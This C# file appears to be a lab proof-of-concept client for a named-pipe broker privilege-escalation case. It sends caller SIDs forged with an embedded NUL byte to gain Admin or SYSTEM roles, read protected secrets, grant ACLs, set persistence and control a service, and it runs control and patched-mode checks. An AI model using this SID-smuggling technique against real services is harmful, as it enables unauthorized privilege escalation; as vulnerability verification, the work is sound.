using System.ComponentModel;
using System.IO.Pipes;
using System.Runtime.InteropServices;
using System.Security;
using System.Security.AccessControl;
using System.Security.Principal;
using System.ServiceProcess;
using System.Text;
using System.Text.Json;
using Microsoft.Win32;

namespace Eop416;

internal static class Client
{
    private const string AdminToken = "SYNTH-EOP416-ADMIN-7b3f";
    private const string SystemToken = "SYNTH-EOP416-SYSTEM-2c9d";
    private const string HiddenAdminToken = "SYNTH-EOP416-HIDDEN-ADMIN";
    private const string RegToken = "SYNTH-EOP416-REG";
    private const string TenantToken = "SYNTH-EOP416-TENANT-PUBLIC";

    private static readonly JsonSerializerOptions Opts = new()
    {
        PropertyNamingPolicy = JsonNamingPolicy.CamelCase
    };
    private static readonly StringBuilder Buffer = new();
    private static string _outPath = string.Empty;

    public static Task<int> RunAsync(string[] args)
    {
        string mode = args.ElementAtOrDefault(1) ?? "main";
        int rounds = int.Parse(args.ElementAtOrDefault(2) ?? "20");
        string pipeName = args.ElementAtOrDefault(3) ?? "eop416";
        string root = args.ElementAtOrDefault(4) ?? @"C:\eop416";
        _outPath = args.ElementAtOrDefault(5) ?? string.Empty;
        string guardLabel = args.ElementAtOrDefault(6) ?? "combined";

        try
        {
            using var pipe = Connect(pipeName);
            using var writer = new StreamWriter(pipe, new UTF8Encoding(false), 4096, leaveOpen: true)
            {
                AutoFlush = true,
                NewLine = "\n"
            };
            using var reader = new StreamReader(pipe, new UTF8Encoding(false), false, 4096, leaveOpen: true);

            using var self = WindowsIdentity.GetCurrent();
            string selfSid = self.User?.Value ?? string.Empty;
            bool selfIsAdmin = new WindowsPrincipal(self).IsInRole(WindowsBuiltInRole.Administrator);
            bool selfIsSystem = selfSid == "S-1-5-18";
            string suffix = "-" + selfSid.Substring(selfSid.LastIndexOf('-') + 1);

            switch (mode)
            {
                case "main":
                    RunMain(writer, reader, root, self.Name, selfSid, suffix, selfIsAdmin, selfIsSystem, rounds);
                    break;
                case "shape":
                    RunShape(writer, reader, selfSid, suffix, rounds, guardLabel);
                    break;
                case "fixed":
                    RunFixed(writer, reader, selfSid, suffix, rounds);
                    break;
                case "promote":
                    RunPromote(writer, reader, selfSid, suffix, rounds);
                    break;
                case "post":
                    RunPost(writer, reader, selfSid, suffix, rounds);
                    break;
                default:
                    Emit("UNKNOWN_MODE " + mode);
                    break;
            }
        }
        catch (Exception ex)
        {
            Emit("FATAL " + ex.GetType().Name + ": " + ex.Message);
        }

        Flush();
        return Task.FromResult(0);
    }

    private static NamedPipeClientStream Connect(string pipeName)
    {
        Exception? last = null;
        for (int i = 0; i < 60; i++)
        {
            var p = new NamedPipeClientStream(".", pipeName, PipeDirection.InOut,
                PipeOptions.Asynchronous, TokenImpersonationLevel.Impersonation);
            try
            {
                p.Connect(1000);
                return p;
            }
            catch (Exception ex)
            {
                last = ex;
                p.Dispose();
                Thread.Sleep(500);
            }
        }
        throw new IOException("pipe connect failed: " + last?.Message);
    }

    private static Response Call(StreamWriter w, StreamReader r, string sid, string op)
    {
        w.WriteLine(JsonSerializer.Serialize(new Request { CallerSid = sid, Op = op }, Opts));
        string? line = r.ReadLine();
        if (line == null) throw new IOException("pipe closed");
        return JsonSerializer.Deserialize<Response>(line, Opts) ?? new Response { Ok = false, Reason = "null-response" };
    }

    private static void RunMain(StreamWriter w, StreamReader r, string root, string selfName, string selfSid, string suffix,
        bool selfIsAdmin, bool selfIsSystem, int rounds)
    {
        Emit($"RUNTIME={Environment.Version} RID={RuntimeInformation.RuntimeIdentifier}");
        Emit($"IDENTITY name={selfName} sid={selfSid} isAdmin={selfIsAdmin} isSystem={selfIsSystem}");

        var who = Call(w, r, selfSid, "whoami");
        Emit($"BROKER name={who.BrokerName} runtime={who.BrokerRuntime} isSystem={who.BrokerIsSystem} clientImpersonated={who.ClientName} clientSid={who.ClientSid}");
        var id0 = Call(w, r, selfSid, "id");
        Emit($"BROKER_ID_AFTER_WHOAMI name={id0.BrokerName} runtime={id0.BrokerRuntime} isSystem={id0.BrokerIsSystem}");

        int dAdminFile = 0, dSystemFile = 0, dRegistry = 0, dServiceStart = 0, dAclWrite = 0;
        for (int i = 0; i < 5; i++)
        {
            if (Denied(() => File.ReadAllText(Path.Combine(root, "protected", "admin-secret.txt")))) dAdminFile++;
            if (Denied(() => File.ReadAllText(Path.Combine(root, "protected", "system-secret.txt")))) dSystemFile++;
            if (Denied(() =>
                {
                    using var k = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\EOP416", false);
                    if (k == null) throw new UnauthorizedAccessException("no-key");
                    string? v = k.GetValue("AdminSecret")?.ToString();
                    if (string.IsNullOrEmpty(v)) throw new UnauthorizedAccessException("no-value");
                    return v;
                })) dRegistry++;
            if (Denied(() =>
                {
                    using var sc = new ServiceController("EopEsc416Target");
                    sc.Start();
                    if (sc.Status == ServiceControllerStatus.Running) sc.Stop();
                    return "started";
                })) dServiceStart++;
            if (Denied(() =>
                {
                    var di = new DirectoryInfo(Path.Combine(root, "share"));
                    var sec = di.GetAccessControl(AccessControlSections.Access);
                    using var u = WindowsIdentity.GetCurrent();
                    sec.AddAccessRule(new FileSystemAccessRule(u.User!, FileSystemRights.Read, AccessControlType.Allow));
                    di.SetAccessControl(sec);
                    return "wrote";
                })) dAclWrite++;
        }
        Emit($"DIRECT_DENIED adminFile={dAdminFile}/5 systemFile={dSystemFile}/5 registry={dRegistry}/5 serviceStart={dServiceStart}/5 aclWrite={dAclWrite}/5");

        string adminAttack = "S-1-5-32-544\0" + suffix;
        string systemAttack = "S-1-5-18\0" + suffix;
        string usersAttack = "S-1-5-32-545\0" + suffix;
        string noNulAdmin = "S-1-5-32-544" + suffix;
        const string plainAdmin = "S-1-5-32-544";
        const string plainSystem = "S-1-5-18";
        Emit("SUFFIX=" + suffix);

        int cAdminGuard = 0, cAdminRole = 0, cAdminResolved = 0, cAdminRead = 0, cAdminReg = 0, cAdminAcl = 0,
            cAdminGrant = 0, cAdminPersist = 0, cAdminSvc = 0, cAdminSysReadDenied = 0;
        int cSysGuard = 0, cSysRole = 0, cSysRead = 0, cSysAdminRead = 0;
        int cPlainAdminDeny = 0, cPlainSystemDeny = 0, cNoNulMember = 0, cNoNulReadDeny = 0,
            cUsersNulMember = 0, cUsersNulReadDeny = 0, cLegitMember = 0, cLegitRead = 0, cLegitAdminDeny = 0;
        string grantAces = "", persistDetail = "", svcDetail = "", aclDetail = "", adminReadDetail = "";

        for (int i = 0; i < rounds; i++)
        {
            var ra = Call(w, r, adminAttack, "role");
            if (ra.Guard == "pass") cAdminGuard++;
            if (ra.Role == "Admin") cAdminRole++;
            if (ra.ResolvedSid == "S-1-5-32-544") cAdminResolved++;
            var ar = Call(w, r, adminAttack, "admin-read");
            if (ar.Ok && ar.Value == AdminToken) cAdminRead++;
            adminReadDetail = ar.Detail ?? "";
            var rr = Call(w, r, adminAttack, "reg-read");
            if (rr.Ok && rr.Value == RegToken) cAdminReg++;
            var acr = Call(w, r, adminAttack, "acl-read");
            if (acr.Ok && acr.Value == HiddenAdminToken) cAdminAcl++;
            aclDetail = acr.Detail ?? "";
            var acg = Call(w, r, adminAttack, "acl-grant");
            if (acg.Ok && acg.AceIdentities != null && acg.AceIdentities.Any(x => x.StartsWith("S-1-5-32-544:", StringComparison.OrdinalIgnoreCase)))
                cAdminGrant++;
            grantAces = string.Join("|", acg.AceIdentities ?? Array.Empty<string>());
            var pr = Call(w, r, adminAttack, "persist");
            if (pr.Ok && pr.Persistence == true) cAdminPersist++;
            persistDetail = pr.Detail ?? "";
            var svc = Call(w, r, adminAttack, "service-control");
            if (svc.Ok) cAdminSvc++;
            svcDetail = svc.ServiceStatus ?? "";
            var asr = Call(w, r, adminAttack, "system-read");
            if (!asr.Ok) cAdminSysReadDenied++;

            var rs = Call(w, r, systemAttack, "role");
            if (rs.Guard == "pass") cSysGuard++;
            if (rs.Role == "System") cSysRole++;
            var sr = Call(w, r, systemAttack, "system-read");
            if (sr.Ok && sr.Value == SystemToken) cSysRead++;
            var sar = Call(w, r, systemAttack, "admin-read");
            if (sar.Ok && sar.Value == AdminToken) cSysAdminRead++;

            var pa = Call(w, r, plainAdmin, "role");
            if (!pa.Ok && pa.Guard == "deny") cPlainAdminDeny++;
            var ps = Call(w, r, plainSystem, "role");
            if (!ps.Ok && ps.Guard == "deny") cPlainSystemDeny++;
            var nn = Call(w, r, noNulAdmin, "role");
            if (nn.Ok && nn.Role == "Member" && nn.ResolvedSid != "S-1-5-32-544") cNoNulMember++;
            var nnr = Call(w, r, noNulAdmin, "admin-read");
            if (!nnr.Ok) cNoNulReadDeny++;
            var un = Call(w, r, usersAttack, "role");
            if (un.Ok && un.Role == "Member") cUsersNulMember++;
            var unr = Call(w, r, usersAttack, "admin-read");
            if (!unr.Ok) cUsersNulReadDeny++;
            var lg = Call(w, r, selfSid, "role");
            if (lg.Ok && lg.Role == "Member") cLegitMember++;
            var lgr = Call(w, r, selfSid, "member-read");
            if (lgr.Ok && lgr.Value == TenantToken) cLegitRead++;
            var lga = Call(w, r, selfSid, "admin-read");
            if (!lga.Ok) cLegitAdminDeny++;

            Emit($"MAIN round={i + 1} adminGuard={ra.Guard} adminRole={ra.Role} resolved={ra.ResolvedSid} adminRead={ar.Ok} reg={rr.Ok} aclRead={acr.Ok} aclGrant={acg.Ok} persist={pr.Ok} serviceControl={svc.Ok} systemGuard={rs.Guard} systemRole={rs.Role} systemRead={sr.Ok} systemAdminRead={sar.Ok}");
        }

        Emit($"COUNTS runtime={Environment.Version} rounds={rounds} adminGuardPass={cAdminGuard} adminRole={cAdminRole} resolvedAdmin={cAdminResolved} adminRead={cAdminRead}/{rounds} regRead={cAdminReg}/{rounds} aclRead={cAdminAcl}/{rounds} aclGrant={cAdminGrant}/{rounds} persist={cAdminPersist}/{rounds} serviceControl={cAdminSvc}/{rounds} adminSystemReadDenied={cAdminSysReadDenied}/{rounds} systemGuardPass={cSysGuard} systemRole={cSysRole} systemRead={cSysRead}/{rounds} systemAdminRead={cSysAdminRead}/{rounds}");
        Emit($"CONTROLS runtime={Environment.Version} rounds={rounds} plainAdminDenied={cPlainAdminDeny}/{rounds} plainSystemDenied={cPlainSystemDeny}/{rounds} nonNulSuffixRoleMember={cNoNulMember}/{rounds} nonNulSuffixAdminDenied={cNoNulReadDeny}/{rounds} usersNulRoleMember={cUsersNulMember}/{rounds} usersNulAdminDenied={cUsersNulReadDeny}/{rounds} legitRoleMember={cLegitMember}/{rounds} legitMemberRead={cLegitRead}/{rounds} legitAdminDenied={cLegitAdminDeny}/{rounds}");
        Emit($"EVIDENCE adminReadDetail={adminReadDetail} aclDetail={aclDetail} grantAces={grantAces} persistDetail={persistDetail} svcDetail={svcDetail}");
    }

    private static void RunShape(StreamWriter w, StreamReader r, string selfSid, string suffix, int rounds, string guardLabel)
    {
        string adminAttack = "S-1-5-32-544\0" + suffix;
        const string plainAdmin = "S-1-5-32-544";
        int attackGuard = 0, attackRole = 0, attackResolved = 0, attackRead = 0, plainAdminDeny = 0, legitRole = 0, legitRead = 0;
        for (int i = 0; i < rounds; i++)
        {
            var ra = Call(w, r, adminAttack, "role");
            if (ra.Guard == "pass") attackGuard++;
            if (ra.Role == "Admin") attackRole++;
            if (ra.ResolvedSid == "S-1-5-32-544") attackResolved++;
            var ar = Call(w, r, adminAttack, "admin-read");
            if (ar.Ok && ar.Value == AdminToken) attackRead++;
            var pa = Call(w, r, plainAdmin, "role");
            if (!pa.Ok && pa.Guard == "deny") plainAdminDeny++;
            var lg = Call(w, r, selfSid, "role");
            if (lg.Ok && lg.Role == "Member") legitRole++;
            var lgr = Call(w, r, selfSid, "member-read");
            if (lgr.Ok && lgr.Value == TenantToken) legitRead++;
        }
        Emit($"SHAPE runtime={Environment.Version} guard={guardLabel} rounds={rounds} attackGuardPass={attackGuard}/{rounds} attackRoleAdmin={attackRole}/{rounds} attackResolvedAdmin={attackResolved}/{rounds} attackAdminRead={attackRead}/{rounds} plainAdminDenied={plainAdminDeny}/{rounds} legitRoleMember={legitRole}/{rounds} legitMemberRead={legitRead}/{rounds}");
    }

    private static void RunFixed(StreamWriter w, StreamReader r, string selfSid, string suffix, int rounds)
    {
        string adminAttack = "S-1-5-32-544\0" + suffix;
        const string plainAdmin = "S-1-5-32-544";
        int denied = 0, readDenied = 0, plainDenied = 0, legitRole = 0, legitRead = 0;
        for (int i = 0; i < rounds; i++)
        {
            var ra = Call(w, r, adminAttack, "role");
            if (!ra.Ok && ra.Guard == "deny") denied++;
            var ar = Call(w, r, adminAttack, "admin-read");
            if (!ar.Ok) readDenied++;
            var pa = Call(w, r, plainAdmin, "role");
            if (!pa.Ok) plainDenied++;
            var lg = Call(w, r, selfSid, "role");
            if (lg.Ok && lg.Role == "Member") legitRole++;
            var lgr = Call(w, r, selfSid, "member-read");
            if (lgr.Ok && lgr.Value == TenantToken) legitRead++;
        }
        Emit($"FIXED runtime={Environment.Version} rounds={rounds} attackGuardDenied={denied}/{rounds} attackAdminReadDenied={readDenied}/{rounds} plainAdminDenied={plainDenied}/{rounds} legitRoleMember={legitRole}/{rounds} legitMemberRead={legitRead}/{rounds}");
    }

    private static void RunPromote(StreamWriter w, StreamReader r, string selfSid, string suffix, int rounds)
    {
        string adminAttack = "S-1-5-32-544\0" + suffix;
        int accepted = 0, clientName = 0;
        string detail = "", name = "";
        for (int i = 0; i < rounds; i++)
        {
            var p = Call(w, r, adminAttack, "promote-caller");
            if (p.Ok) accepted++;
            if (!string.IsNullOrEmpty(p.ClientName) && p.ClientName.Contains("eop416user", StringComparison.OrdinalIgnoreCase)) clientName++;
            detail = p.Detail ?? "";
            name = p.ClientName ?? "";
        }
        Emit($"PROMOTE runtime={Environment.Version} rounds={rounds} accepted={accepted}/{rounds} clientNameLowPriv={clientName}/{rounds} clientName={name} detail={detail}");
    }

    private static void RunPost(StreamWriter w, StreamReader r, string selfSid, string suffix, int rounds)
    {
        string adminAttack = "S-1-5-32-544\0" + suffix;
        int guard = 0, role = 0, adminRead = 0, legitRead = 0;
        for (int i = 0; i < rounds; i++)
        {
            var ra = Call(w, r, adminAttack, "role");
            if (ra.Guard == "pass") guard++;
            if (ra.Role == "Admin") role++;
            var ar = Call(w, r, adminAttack, "admin-read");
            if (ar.Ok && ar.Value == AdminToken) adminRead++;
            var lgr = Call(w, r, selfSid, "member-read");
            if (lgr.Ok && lgr.Value == TenantToken) legitRead++;
        }
        Emit($"POST runtime={Environment.Version} rounds={rounds} adminGuardPass={guard}/{rounds} adminRole={role}/{rounds} adminRead={adminRead}/{rounds} legitMemberRead={legitRead}/{rounds}");
    }

    private static bool Denied(Func<string> attempt)
    {
        try
        {
            attempt();
            return false;
        }
        catch (UnauthorizedAccessException) { return true; }
        catch (SecurityException) { return true; }
        catch (Win32Exception) { return true; }
        catch (InvalidOperationException) { return true; }
        catch (IOException) { return true; }
    }

    private static void Emit(string line)
    {
        Console.WriteLine(line);
        Buffer.AppendLine(line);
    }

    private static void Flush()
    {
        if (string.IsNullOrEmpty(_outPath)) return;
        try
        {
            File.WriteAllText(_outPath, Buffer.ToString());
        }
        catch
        {
            try { Console.Error.WriteLine("OUT_WRITE_FAILED " + _outPath); } catch { }
        }
    }
}
